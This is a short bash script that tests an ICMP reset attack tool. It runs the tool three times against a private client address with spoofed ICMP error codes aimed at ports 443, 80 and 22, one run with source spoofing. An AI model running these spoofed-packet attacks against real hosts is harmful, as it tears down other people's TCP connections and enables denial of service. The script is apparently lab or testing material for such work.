#!/bin/bash
# Test script for ICMP reset attack tool

echo "Testing ICMP Reset Attack Tool"
echo "=============================="

# Test 1: Single code attack
echo -e "\n[Test 1] Single ICMP code (Port Unreachable)"
sudo ./icmp-reset-attack -c 192.168.1.100 -s 8.8.8.8 -p 443 -d 54321 -C 3 -n 5 -D 100

# Test 2: All codes (small test)
echo -e "\n\n[Test 2] Testing all ICMP codes (2 packets each)"
sudo ./icmp-reset-attack -c 192.168.1.100 -s 8.8.8.8 -p 80 -d 54321 -a -n 2 -D 50

# Test 3: Verbose mode with spoofing
echo -e "\n\n[Test 3] Verbose mode with source spoofing"
sudo ./icmp-reset-attack -c 192.168.1.100 -s 8.8.8.8 -p 22 -d 54321 -C 13 -n 3 -D 200 -r -v

echo -e "\n\nAll tests completed!"
